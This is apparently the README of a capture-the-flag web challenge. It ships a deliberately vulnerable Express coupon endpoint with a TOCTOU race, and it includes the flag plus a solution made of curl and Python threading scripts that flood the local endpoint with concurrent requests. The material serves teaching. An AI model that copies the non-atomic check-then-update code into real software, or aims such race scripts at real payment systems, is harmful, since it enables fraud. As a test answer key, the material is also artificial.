# ⚡ The Turbo Coupon - Race Condition Challenge

## 📋 Challenge Information

| Field | Value |
|-------|-------|
| **Difficulty** | MEDIUM |
| **Category** | Web - Race Condition (TOCTOU) |
| **Points** | 250-350 (suggested) |
| **Flag** | `CTF{sp33d_1s_k3y_r4c3_c0nd1t10n}` |

---

## 🚀 Quick Start

```bash
docker build -t turbo-coupon .
docker run -d -p 42069:42069 turbo-coupon
```

Access: **http://localhost:42069**

---

## 📖 Scenario

> *Welcome to Turbo Coupon Store!*
>
> *You start with $0. There's a one-time coupon `START100` worth $100.*
> *The FLAG costs $200. You need to use the coupon twice (or more)!*

---

## 🎯 Vulnerability: TOCTOU Race Condition

**The Bug:**
```javascript
// Time-of-Check
if (user.couponUsed) {
    return res.status(400).json({ error: 'Coupon already used!' });
}

// 100ms delay - VULNERABILITY WINDOW
await new Promise(resolve => setTimeout(resolve, 100));

// Add money
user.balance += 100;

// Time-of-Use (too late!)
user.couponUsed = true;
```

Multiple simultaneous requests pass the check before any marks the coupon as used.

---

## 🎮 Solution

### Step 1: Get Session Cookie
Apply coupon once normally, copy `connect.sid` cookie.

### Step 2: Reset Account
Click reset to start fresh.

### Step 3: Race Attack

**Using curl:**
```bash
for i in {1..20}; do
  curl -X POST http://localhost:42069/api/apply-coupon \
    -H "Content-Type: application/json" \
    -d '{"code":"START100"}' \
    -b "connect.sid=YOUR_COOKIE" &
done
wait
```

**Using Python:**
```python
import threading
import requests

url = "http://localhost:42069/api/apply-coupon"
cookies = {"connect.sid": "YOUR_COOKIE"}
data = {"code": "START100"}

def race():
    r = requests.post(url, json=data, cookies=cookies)
    print(r.json())

threads = [threading.Thread(target=race) for _ in range(20)]
for t in threads: t.start()
for t in threads: t.join()
```

### Step 4: Buy Flag
Balance should be $200+. Buy the flag!

---

## 📚 Learning Objectives

1. **Race Conditions** - When timing matters in security
2. **TOCTOU bugs** - Time-of-Check to Time-of-Use vulnerabilities  
3. **Atomic operations** - Why they matter for critical sections
4. **Concurrent testing** - Using threading tools for exploitation

---

## 🗂️ Files

```
MEDIUM/2/
├── server.js         # Express with race condition
├── package.json
├── Dockerfile
├── README.md
└── public/
    ├── index.html    # E-commerce UI
    ├── style.css     # Modern gradient theme
    └── app.js        # Frontend
```

**Port:** 42069

---

## 🏷️ Tags

`web` `race-condition` `toctou` `concurrency` `medium`
